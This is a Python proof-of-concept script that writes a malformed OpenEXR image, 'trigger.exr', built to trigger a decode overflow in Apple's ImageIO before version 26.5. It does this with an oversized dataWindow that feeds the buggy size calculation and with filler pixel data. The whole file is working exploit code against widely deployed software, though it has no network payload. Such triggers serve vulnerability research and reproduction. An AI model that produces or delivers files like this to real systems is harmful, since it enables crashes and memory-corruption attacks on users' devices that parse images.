#!/usr/bin/env python3
"""Build a minimal EXR that trips the ImageIO Apple EXR decode overflow (pre-26.5)."""

import struct

EXR_MAGIC = 0x01312F76
OUTPUT = "trigger.exr"


def write_string(data, s):
    data.extend(s.encode() if isinstance(s, str) else s)
    data.extend(b"\x00")


def write_attr(data, name, type_name, value_bytes):
    write_string(data, name)
    write_string(data, type_name)
    data.extend(struct.pack("<I", len(value_bytes)))
    data.extend(value_bytes)


def write_box2i(xmin, ymin, xmax, ymax):
    return struct.pack("<iiii", xmin, ymin, xmax, ymax)


def write_v2f(x, y):
    return struct.pack("<ff", x, y)


def write_chlist_extended(channels):
    data = bytearray()
    for name, pixel_type, x_sampling, y_sampling in channels:
        write_string(data, name)
        data.extend(struct.pack("<I", pixel_type))
        data.extend(struct.pack("<B", 0))
        data.extend(b"\x00\x00\x00")
        data.extend(struct.pack("<ii", x_sampling, y_sampling))
    data.extend(b"\x00")
    return bytes(data)


def generate_exr_overflow_trigger(filename, width, height):
    num_channels = 4

    header = bytearray()
    header.extend(struct.pack("<I", EXR_MAGIC))
    header.extend(struct.pack("<I", 2))

    chlist = write_chlist_extended([
        ("A", 2, 1, 1),
        ("B", 2, 1, 1),
        ("G", 2, 1, 1),
        ("R", 2, 1, 1),
    ])
    write_attr(header, "channels", "chlist", chlist)
    write_attr(header, "compression", "compression", struct.pack("<B", 0))

    # values fed into the buggy size calculation
    write_attr(header, "dataWindow", "box2i", write_box2i(0, 0, width - 1, height - 1))

    # display window can stay small; not used for that malloc path
    write_attr(header, "displayWindow", "box2i", write_box2i(0, 0, 99, 99))

    write_attr(header, "lineOrder", "lineOrder", struct.pack("<B", 0))
    write_attr(header, "pixelAspectRatio", "float", struct.pack("<f", 1.0))
    write_attr(header, "screenWindowCenter", "v2f", write_v2f(0.0, 0.0))
    write_attr(header, "screenWindowWidth", "float", struct.pack("<f", 1.0))
    header.extend(b"\x00")

    scanline_size = width * num_channels * 4

    offsets = bytearray()
    pixel_data_start = len(header) + height * 8
    for _ in range(height):
        offsets.extend(struct.pack("<Q", pixel_data_start))

    pixel_data = bytearray()
    pixel_data.extend(struct.pack("<i", 0))
    pixel_data.extend(struct.pack("<I", scanline_size))
    pixel_data.extend(b"\x41" * scanline_size)

    with open(filename, "wb") as f:
        f.write(header)
        f.write(offsets)
        f.write(pixel_data)

    print(f"wrote {filename} ({width}x{height})")


if __name__ == "__main__":
    generate_exr_overflow_trigger(OUTPUT, 16384, 65536)
